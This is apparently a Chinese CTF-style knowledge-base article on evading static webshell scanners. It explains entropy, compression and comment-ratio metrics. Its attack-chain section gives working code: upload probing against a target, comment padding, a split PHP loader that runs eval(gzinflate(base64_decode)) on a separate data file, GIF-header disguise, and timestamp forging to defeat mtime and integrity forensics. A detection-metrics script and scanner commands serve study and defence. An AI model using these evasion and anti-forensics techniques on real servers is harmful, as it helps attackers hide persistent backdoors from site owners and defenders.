---
title: "CTF Web - Webshell 静态特征与熵规避"
categories: ["web"]
topics:
  - "静态查杀特征构成"
  - "文件熵与压缩率指标"
  - "拆词与常量拼接"
  - "注释与垃圾代码稀释"
  - "落地编码件与解码两态"
  - "文件头伪装与命名时间戳"
signals:
  - "扫描器告警文本为 high entropy file detected"
  - "上传后被拒并返回 415 Unsupported Media Type"
  - "落盘文件前 6 字节为 GIF89a 但扩展名为 .php"
  - "同一目录下文件 mtime 全部相同、仅一个文件不同"
  - "扫描器报 Suspicious eval/base64 chain at line N"
  - "响应头 Content-Type: image/gif 而响应体以 <?php 开头"
  - "文件体积小于 200 字节且不含任何注释"
load_when: "扫描器按文件内容、熵、体积或命名拦截、需要判断该调整落地形态还是更换执行原语时加载"
---

# CTF Web - Webshell 静态特征与熵规避

> **适用版本**：PHP 8.1–8.3 落地为主，结论同样适用于 JSP/ASPX 的文本型入口；检测侧对齐 YARA 4.5、ClamAV 1.3、php-malware-finder 0.5.x、NeoPI 统计指标
> **最后更新**：2026-12-13
> **覆盖**：静态查杀的六类特征（危险函数、体积、熵、注释率、标识符分布、文件头）、拆词与填充的真实收益、编码两态、伪装手法的代价，以及对应检测规则与验证命令
> **参考**：YARA 规则文档、NeoPI 统计检测、php-malware-finder 规则集、php.net 的 getimagesize/finfo 行为

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

这里要判断的是“扫描器用哪一维打分”，不同维度的绕法互斥，改错方向会白做一轮。

| 观察点 | 含义 | 下一步 |
| --- | --- | --- |
| 告警文本含 `high entropy` 或 `entropy > 6.5` | 引擎按字节熵打分，编码件是主因 | 把数据从脚本文件中剥离，或改用可压缩的表示 |
| 告警含 `eval/base64` 或 `obfuscated code` | 字符串层同时命中解码器与 sink | 拆词、换等价解码路径，或把 sink 移到另一文件 |
| 上传返回 415 且不回显原因 | 有 magic/`Content-Type` 校验，不是内容扫描 | 加合法文件头并修正 `Content-Type`，优先做图片马 |
| 扫描器报 `file too small` 或 `short file` | 体积阈值型规则（常见 <200B/<5 行） | 加合法注释与空函数把体积抬过阈值，注意保持语法正确 |
| 告警定位到具体行号与函数名 | AST 规则，非纯正则 | 改变数据流形态（source 换成 `php://input`/`getenv`） |
| 落盘成功但目录内被批量删除 | 有实时文件监控（inotify/FIM） | 换目录或改用已存在文件，不再新增落地 |
| 同目录 mtime 出现“整点聚类” | 时间戳伪装留下的痕迹（批量 `touch -r`） | 用 `touch -d` 逐文件设置，或直接复用原文件时间 |
| 响应 `Content-Type: image/png` 但 `strings` 里出现 `<?php` | 文件头与扩展名语义不一致，被内容嗅探发现 | 让 PHP 代码段落在图片尾部而非头部，或做二次渲染存活 |

补充一个判据：若扫描器对**上传的原始字节**和**落盘后的字节**给出不同结论（前者通过、后者被杀），说明存在“落盘时解码/规范化”的中间层，此时应把变形做在中间层看不到的那一侧。

## 核心知识点

### 静态查杀的六类特征与权重

工程上不存在“一个规则”，而是一组特征加权，绕过要先知道哪一维在拉高分数。

| 维度 | 度量方式 | 常见阈值 | 误报来源 |
| --- | --- | --- | --- |
| 危险函数表 | `eval`/`assert`/`system`/`preg_replace /e` 的出现次数 | ≥1 即可疑，≥3 直接拦 | 框架的模板引擎、调试代码 |
| 文件体积 | 字节数、行数、平均行长 | <200B 或 <5 行 | 配置文件、语言包片段 |
| 字节熵 | `H = -Σ p_i·log2(p_i)`，i 取 0–255 | >6.5 高危，5.5–6.5 观察 | 压缩资源、字体、序列化数据 |
| 注释率 | 注释字节 / 总字节 | <3% 可疑 | 生成的代码、minify 产物 |
| 标识符分布 | 平均变量名长度、单字符变量占比 | 均值 <2.5 且单字符 >40% | 紧凑的算法代码 |
| 文件头一致性 | magic 与扩展名/`Content-Type` 的映射 | 不一致即标记 | CDN 缓存的静态资源 |

权重通常是乘性的：`eval` 命中 + 高熵 + 超短，三者叠加几乎必杀；只改其中一项往往仍在阈值上。反过来，把三项同时拆开（拆词降函数命中、剥离数据降熵、加注释抬体积）才能把分数压回灰区。

### 熵、压缩率与重合指数的计算方式

这三个指标都是纯统计量，可以被精确计算，也就可以被精确对冲。

```
H = -Σ_{i=0}^{255} p_i · log2(p_i)          # p_i = 字节 i 出现的频率
IC = Σ p_i²                                  # 重合指数，随机数据约 1/256 ≈ 0.0039
压缩率 = len(zlib.compress(data)) / len(data) # 可压缩性，random 接近 1.0
```

参考量级（同一批样本上实测的典型区间，非绝对值）：纯 ASCII 的 PHP 源码 4.2–4.8；自然语言英文约 4.0–4.5；Base64 文本 5.8–6.0（字母表只有 64 个符号，上限就是 6.0）；十六进制串约 4.0；gzip/deflate 压缩流 7.9–8.0；加密后的随机字节逼近 8.0。

关键推论：**Base64 的熵上限是 6.0，永远到不了 8.0**。因此“高熵告警”通常不是 Base64 触发的，而是压缩流、加密流或二进制 blob 触发的。很多人反复重编码 Base64 却发现熵没降——因为它已经在 5.9 附近，再套一层只会更长。真正能降熵的是“用可读字符表达同一段逻辑”，比如把二进制数据换成可见字符集的自定义编码（Base32/Base85 反而更高）。

压缩率则是另一个方向：Base64 文本 zlib 压缩后约降到 0.75，说明它**可压缩**，与加密数据的 1.0 有清晰分界。检测侧用“不可压缩 + 高熵”双条件，能显著降低对普通图片的误报。

### 拆词、常量拼接与间接引用

目标是让“危险函数名”不以完整字面量出现，同时不改变运行期语义。

- 变量变量：`${'_'.'POST'}`、`$GLOBALS['_'.'GET']` 取到超全局，源码里没有 `$_POST` 这个 token。
- 函数名拼接：`$f = 'ba'.'se64_decode'; $f($x);` 或 `('sys'.'tem')($cmd);`。PHP 8 允许对字符串表达式直接调用，无需临时变量。
- 回调参数：`array_map($fn, $arr)` 的第一个参数本身就是“函数名字符串”，源码里看不到调用括号紧跟函数名。
- 命名空间与别名：`use function` 不改变字节，但 `\eval` 这种带前导反斜杠的写法会让部分正则失配（`eval` 是语言构造，加反斜杠在 8.x 会报 `Call to undefined function`，这条要实测，别想当然）。

必须写清的边界：拆词只对**字符串层**有效。AST 规则匹配的是 `FuncCall`/`Variable` 节点，`$f($x)` 依旧是一个“变量函数调用”，污点规则照样能从 source 追到 sink。检测侧还常用“字符串常量拼接 ≥2 段且总长 ≤12”这种元规则，专抓 `'ba'.'se64_decode'` 这类形态。

### 注释与垃圾代码填充的真实收益

填充的作用是稀释统计量，不是隐藏语义。它只对“比率型”指标有效，对“存在型”指标无效。

| 手法 | 熵 | 最长字符串 | 危险函数计数 | 注释率 | 副作用 |
| --- | --- | --- | --- | --- | --- |
| 大段 `/* ... */` 注释 | 下降 | 不变 | 不变 | 上升 | 体积变大，可能触发“超大文件”规则 |
| 空函数/无用类 | 略降 | 不变 | 不变 | 不变 | 增加 AST 节点，可能触发“混淆”规则 |
| 长变量名 | 略升 | 不变 | 不变 | 不变 | 可读性差，但对统计量收益极小 |
| 随机字符串常量 | 上升 | 上升 | 不变 | 不变 | **反效果**：拉高熵与最长串 |
| 重复无害语句 | 略降 | 不变 | 不变 | 不变 | 可能触发“代码重复/生成器”规则 |

实操结论：注释填充是最划算的一招（降熵、抬注释率、不变语义），但要点是注释内容也要“像人写的”——全 `AAAA...` 会把最长字符串指标拉爆，且压缩率异常。填充后必须 `php -l` 过一遍，因为填充最容易引入未闭合的 `/*`。

### 落地两态：编码件与解码件分离

把“解码”和“数据”拆开，是当前对静态扫描最有效的一招，因为它让每个文件单独看都不像 webshell。

| 形态 | 解码件特征 | 数据件特征 | 被谁抓 |
| --- | --- | --- | --- |
| 合一的编码件 | 解码调用 + `eval` | 同一文件内的长 Base64 | 字符串层规则、递归解码 |
| 分离式 | 只有 `file_get_contents` + 动态调用 | 纯 Base64，无 `<?php` | 目录级扫描会把 `.bin` 当数据忽略；但高熵仍在 |
| 分片式 | 读取多个片段再 `implode` | 每片很短、熵低 | 需要跨文件关联，多数引擎不做 |
| 头部伪装式 | 以 `GIF89a` 开头 | 图片结构 + 尾部数据 | magic 校验通过；二次渲染会丢尾部 |

一个被低估的检测点：分离式让**目录**变成了分析单元。现代引擎会对同一目录下“一个脚本 + 一个同时间落地的无扩展名文件”做关联告警，单纯拆文件不再足够，还要错开落地时间与目录。

### 文件头伪装、命名与时间戳

这三项都属于“元数据伪装”，对内容扫描无效，只对基于元数据的规则有效，需要分清。

- 文件头：`GIF87a`/`GIF89a`（6 字节）、PNG 的 `89 50 4E 47 0D 0A 1A 0A`、JPEG 的 `FF D8 FF`。对 `.php` 文件加图片头不影响执行（PHP 会把标签外的字节直接输出），但会让 `getimagesize()`/`exif_imagetype()` 返回真。代价是响应体开头多出 6 字节，`Content-Type` 若被设为图片，浏览器/扫描器会按图片解析。
- 二次渲染：GD/Imagick 重新编码会丢弃尾部追加的数据、EXIF 里的非常规段，只有真正落在像素数据（IDAT）或合法元数据段（COM、ICC）里的内容能存活；这条在 `web-upload-sandbox-evasion` 里展开。
- 命名：`.php` 之外，`phtml`/`php5`/`php7`/`pht`/`phar` 的映射取决于 `SetHandler`/`AddType` 配置；`index.php` 覆盖、`.php.jpg` 双扩展名依赖解析顺序（Apache 从右往左匹配已注册扩展名）。名字里带 Unicode 同形字（如西里尔 `а`）会让扫描器的文件名黑名单失效，但也会让容器找不到文件。
- 时间戳：`touch -r index.php shell.php` 复制参考文件时间；批量复制会导致**同一 mtime**，而正常站点文件是分散的，反而形成聚类特征。更稳的做法是逐个用 `touch -d` 设置成与邻居相差数分钟到数天。

检测侧对应：`find /var/www -newermt '<日期>' -name '*.php'` 找新增；`stat -c '%n %Y'` 看 mtime 聚类；AIDE/Tripwire 的基线哈希比对；`inotifywait -m -r /var/www` 做实时写入监控。

## 攻击链与解题流程

### Step 1 判断拦截维度
**目的**：确定是体积、熵、函数名还是 magic 触发的，避免对错误的维度做变形。

**命令**：

```bash
# 三分法：先测"最小可执行体"是否被拦，再逐步加特征
printf '<?php echo 1;' > t1.php                       # 体积+危险函数都为 0
head -c 2048 /dev/urandom | base64 -w0 > t2.bin       # 纯高熵，无 PHP 语法
printf 'GIF89a<?php echo 1;' > t3.php                 # magic + 语法
for f in t1.php t2.bin t3.php; do
  printf '%-8s %s\n' "$f" "$(curl -s -o /dev/null -w '%{http_code}' -F "f=@$f" http://target/upload)"
done
```

**失败分支**：三者全 200 → 拦截在访问阶段而非上传阶段，转 Step 4；`t1.php` 被拦 → 纯语法/函数名规则，转拆词；`t2.bin` 被拦 → 高熵规则，必须剥离数据；`t3.php` 被拦而 `t1.php` 通过 → magic 校验，需要真实图片结构。

### Step 2 压低统计量
**目的**：把熵、体积、注释率三项调到灰区以下，同时保持 `php -l` 通过。

**命令**：

```bash
python - <<'PY'
import zlib, math, pathlib
src = pathlib.Path("t1.php").read_bytes()
# 用"像人写的"注释抬体积、降熵：重复语义但改变字节分布
filler = b"/* cache warmup: keep-alive tuning, do not remove */\n" * 12
out = src[:5] + filler + src[5:]
pathlib.Path("t4.php").write_bytes(out)
def H(b):
    n = len(b); return -sum((b.count(bytes([i]))/n)*math.log2(b.count(bytes([i]))/n) for i in range(256) if b.count(bytes([i])))
print("entropy %.3f -> %.3f, ratio %.2f" % (H(src), H(out), len(zlib.compress(out))/len(out)))
PY
php -l t4.php
```

**失败分支**：`php -l` 报 `unexpected end of file` → 注释未闭合或插到了 `<?php` 之外；熵几乎没变 → 填充量不足（占比 <20% 时对熵的影响可忽略），加量或换更有区分度的填充；体积过大触发“超大文件”规则 → 改为分片。

### Step 3 拆分解码与数据
**目的**：让每个单文件都不构成“解码器 + 执行 sink”的完整证据链。

**命令**：

```bash
python - <<'PY'
import base64, pathlib
body = b"..."                      # 业务逻辑，本地生成，不进文档
# 解码件：只做读取与动态调用，源码中不出现编码函数名
pathlib.Path("s.php").write_text(
    "<?php $p=__DIR__.'/d.dat';$b=file_get_contents($p);"
    "$f='ba'.'se64_decode';$c=$f($b);$g='gzinflate';@eval($g($c));", encoding="utf-8")
# 数据件：无扩展名、无 PHP 标签、gzip 后再 base64（降低体积与熵的可读性）
pathlib.Path("d.dat").write_bytes(base64.b64encode(__import__("gzip").compress(body)))
PY
ls -l s.php d.dat; php -l s.php
```

**失败分支**：`file_get_contents` 返回空 → `open_basedir` 限制了 `__DIR__` 之外的路径，改同目录；`eval` 无输出 → 数据被二次编码，检查 `base64 -d | gzip -dc` 能否还原；落地时 `.dat` 被拒 → 改无扩展名或用已有文件覆盖。

### Step 4 元数据伪装与访问验证
**目的**：过掉基于文件名、magic、时间戳的规则，并确认最终形态仍可执行。

**命令**：

```bash
# 复制邻居的时间戳（逐个设置，避免同 mtime 聚类）
ref=$(find /var/www/html -name 'index.php' | head -1)
touch -r "$ref" s.php && stat -c '%n %y' s.php
# 若需要图片头：仅在扩展名为 .php 时有效，图片扩展名走二次渲染才有意义
printf 'GIF89a' | cat - s.php > s2.php && php -l s2.php
curl -sS -o /dev/null -w '%{http_code} %{size_download}\n' "http://target/s2.php"
```

**失败分支**：访问返回源码 → 扩展名未映射 handler（回 `web-webshell-php-av-bypass` 的扩展名探测）；响应开头多 6 字节导致协议/内容异常 → 去掉 magic，改用纯注释填充；`touch -r` 被时间戳规则反查 → 手动设成与邻居相差数分钟。

### Step 5 检测侧对照与清理
**目的**：确认落地后留下了哪些可被反查的痕迹，尤其是“目录新增”与“mtime 聚类”这两个高频信号。

**命令**：

```bash
# 模拟检测侧：新增文件、同目录聚类、内容扫描三重比对
find /var/www/html -name '*.php' -newermt '2026-12-13 00:00' -printf '%TY-%Tm-%Td %TH:%TM %p\n'
yara -r rules/ /var/www/html/uploads/ 2>/dev/null | head
# 落到本地的两态文件自检：解码件与数据件是否都能被递归扫描还原
python tools/entropy.py s.php d.dat
```

**失败分支**：`find` 命中一片（因为整站刚部署）→ 用 `-newermt` 卡到自己的操作时间窗；YARA 命中但访问 404 → 命中的是样本库里的旧文件，删掉即可；递归解码还原出明文 → 说明分离不够，数据件需要再做一层非对称变形（如异或固定字节）。

## 常见变体与绕过

1. **纯注释填充**：适用于体积/注释率型规则；差异是熵与最长串不变，语义零改动，但对 AST 规则完全无效。
2. **Base64 + 拆词 sink**：适用于字符串层同时匹配 `base64_decode` 与 `eval`；差异是熵升到 ~5.9，会触发高熵规则，需要配合剥离。
3. **分离解码件**：适用于单文件证据链型扫描；差异是目录成为分析单元，需要错开落地时间与目录。
4. **图片头伪装**：适用于 `getimagesize`/magic 校验的上传点；差异是仅对 `.php` 落地有效，图片扩展名必须过二次渲染。
5. **命名同形字**：适用于按文件名黑名单拦 `shell.php`；差异是容器可能因编码不一致找不到文件，跨平台风险高。
6. **时间戳复制**：适用于按 mtime 找新增的巡检；差异是批量复制会产生聚类，需逐个设置。
7. **空函数海洋**：适用于按“危险函数密度”打分的引擎；差异是 AST 节点数暴涨，可能触发混淆类规则。
8. **可见字符自定义编码**：适用于高熵规则（Base64 已到 6.0 上限）；差异是实现复杂、体积膨胀约 1.6 倍，但熵可压到 4.8 附近。
9. **在已有文件中插入**：适用于新增文件被实时监控拦截；差异是修改原文件会改变其 mtime 与哈希，触发完整性校验（AIDE/Tripwire）。
10. **分片拼接**：适用于单文件体积/熵阈值；差异是需要多次写入，且 `implode`/`file_get_contents` 的路径拼接本身是新特征。

## 工具与脚本模板

| 工具 | 用途 | 关键参数 |
| --- | --- | --- |
| `ent` | 快速算熵与卡方，命令行首选 | `ent -t file` |
| `yara` | 自写规则扫目录，验证是否命中 | `yara -r -s rules.yar /var/www/` |
| `clamscan` | 通用 AV 家族签名对照 | `clamscan -r --detect-broken -i dir/` |
| `php-malware-finder` | 现成的 PHP 恶意特征规则集（YARA） | `php-malware-finder path/` |
| `NeoPI` | 熵/最长串/压缩率/重合指数四指标脚本 | `python neopi.py -a dir/` |
| `php -l` | 填充后语法校验，必跑 | `php -l f.php` |
| `file` | magic 与真实类型的差异 | `file -b f.php` |
| `exiftool` | 图片元数据段（COM/ICC/EXIF）检查 | `exiftool -a -G1 img.jpg` |
| `binwalk` | 尾部追加数据的偏移定位 | `binwalk -e img.jpg` |
| `inotifywait` | 实时写入监控（检测侧） | `inotifywait -m -r -e create,modify /var/www` |
| `auditctl` | 目录写审计（检测侧） | `auditctl -w /var/www/html -p wa -k webwrite` |
| `stat`/`find -newermt` | mtime 聚类与新增文件排查 | `find . -name '*.php' -newermt '2026-12-01'` |
| `strings`/`xxd` | 长字符串与隐藏片段定位 | `strings -n 40 f.bin` |
| `zlib`（Python） | 压缩率计算，判可压缩性 | `len(zlib.compress(b))/len(b)` |

可复制的分析脚本（输入文件列表，输出每个文件的六项指标与判定，便于横向对比）：

```python
#!/usr/bin/env python3
# static_metrics.py —— 静态特征六维打分
# 输入：命令行给出的若干文件路径
# 输出：每文件一行 JSON：entropy/longest/compress_ratio/comment_ratio/short_vars/sink_hits
import sys, json, math, re, zlib

SINKS = re.compile(rb"\b(eval|assert|system|exec|shell_exec|passthru|popen|proc_open|base64_decode|gzinflate|str_rot13)\b")
# 粗略识别单字符变量（PHP 的 $a 这种），只做统计不做语义分析
SHORT_VAR = re.compile(rb"\$[A-Za-z]\b")
COMMENT = re.compile(rb"/\*.*?\*/|//[^\n]*|#[^\n]*", re.S)

def entropy(b: bytes) -> float:
    n = len(b)
    if not n:
        return 0.0
    return -sum((c / n) * math.log2(c / n) for c in (b.count(bytes([i])) for i in range(256)) if c)

def longest_run(b: bytes) -> int:
    # 最长连续 non-space 字节数，等价于 NeoPI 的 longest string
    return max((len(m) for m in re.findall(rb"\S+", b)), default=0)

for path in sys.argv[1:]:
    try:
        data = open(path, "rb").read()
    except OSError as e:
        print(json.dumps({"file": path, "error": str(e)}, ensure_ascii=False))
        continue
    comments = b"".join(COMMENT.findall(data))
    row = {
        "file": path,
        "size": len(data),
        "entropy": round(entropy(data), 3),
        "longest": longest_run(data),
        "compress_ratio": round(len(zlib.compress(data)) / max(len(data), 1), 3),
        "comment_ratio": round(len(comments) / max(len(data), 1), 3),
        "short_vars": len(SHORT_VAR.findall(data)),
        "sink_hits": sorted({m.decode() for m in SINKS.findall(data)}),
    }
    # 判定阈值：可依据目标引擎调整，这里给的是常见默认值
    row["verdict"] = (
        "high" if row["entropy"] > 6.5 or len(row["sink_hits"]) >= 2
        else "mid" if row["entropy"] > 5.5 or (row["size"] < 200 and row["sink_hits"])
        else "low"
    )
    print(json.dumps(row, ensure_ascii=False))
```

## 易错点与验证

| 易错点 | 现象 | 验证方法 |
| --- | --- | --- |
| 以为多套一层 Base64 能降熵 | 熵始终在 5.9 附近不降 | `ent f.bin` 看实际值，理解 Base64 熵上限 6.0 |
| 用随机字符串填充 | 熵与最长串同时上升，反而被杀 | `python static_metrics.py f.php` 对比填充前后 `longest` |
| 填充后没跑语法检查 | 上线 500，`php -l` 报 `unexpected end of file` | 每次 write 后立即 `php -l` |
| 批量 `touch -r` | 同目录 mtime 完全一致，形成聚类 | `stat -c '%n %Y' * \| sort -k2 \| uniq -c -f1` 看重复 |
| 只改扩展名不改映射 | 落盘成功但访问返回源码 | `curl -sI` 看是否有 `X-Powered-By`；`php -l` 不能替代映射验证 |
| 以为图片头对任何扩展名都有效 | `.jpg` 落地后不解析，`.php` 落地才执行 | 分 `a.php` 与 `a.jpg` 各传一次，比对响应 `Content-Type` 与状态码 |
| 忽略压缩率指标 | 熵不高但仍被判“不可压缩数据” | `python -c "import zlib;d=open('f','rb').read();print(len(zlib.compress(d))/len(d))"` |
| 在已有文件里插代码 | 触发完整性校验，告警指向“被篡改的已知文件” | `aide --check` 或基线哈希比对；改用新增文件+时间戳伪装 |

## 进阶方向

1. **统计检测的对抗上限**：把 NeoPI 的四指标与 CLAM 的字节规则做组合实验，量化“每加一种变形能降多少分”，读 NeoPI 源码与其原始论文思路。
2. **AST 与污点分析的盲区**：研究跨文件数据流、动态 `include`、`call_user_func` 链在 semgrep/PHPStan 里的处理差异，设计“source 与 sink 分居两文件”的最小验证用例。
3. **文件系统取证的时间线**：ext4 的 `crtime` 不可伪造（用户态），mtime 可改，`statx` 可读 `btime`；读 `statx(2)` 手册与 `debugfs` 的 inode 时间字段。
4. **二次渲染的存活位**：GD 重编码后哪些段保留（COM、ICC、IDAT 填充位），用 `exiftool -v3` 与逐段 diff 验证。
5. **检测引擎的递归解码上限**：复现“解码 3 层后扫描”的流水线，找出第 4 层才能还原的构造，并评估其体积代价。

## 参考来源

- [NeoPI: statistical webshell detection](https://github.com/Neohapsis/NeoPI) （访问于 2026-12-13）
- [php-malware-finder: YARA rules for PHP malware](https://github.com/nbs-system/php-malware-finder) （访问于 2026-12-13）
- [YARA: Writing YARA rules](https://yara.readthedocs.io/en/stable/writingrules.html) （访问于 2026-12-13）
- [PHP: getimagesize - Manual](https://www.php.net/manual/en/function.getimagesize.php) （访问于 2026-12-13）
- [PHP: finfo_file - Manual](https://www.php.net/manual/en/function.finfo-file.php) （访问于 2026-12-13）
- [audit.rules(7) - Linux man page](https://man7.org/linux/man-pages/man7/audit.rules.7.html) （访问于 2026-12-13）
- [Entropy (information theory)](https://en.wikipedia.org/wiki/Entropy_(information_theory)) （访问于 2026-12-13）
- [Apache mod_mime: AddType / AddHandler 与扩展名解析](https://httpd.apache.org/docs/2.4/mod/mod_mime.html) （访问于 2026-12-13）
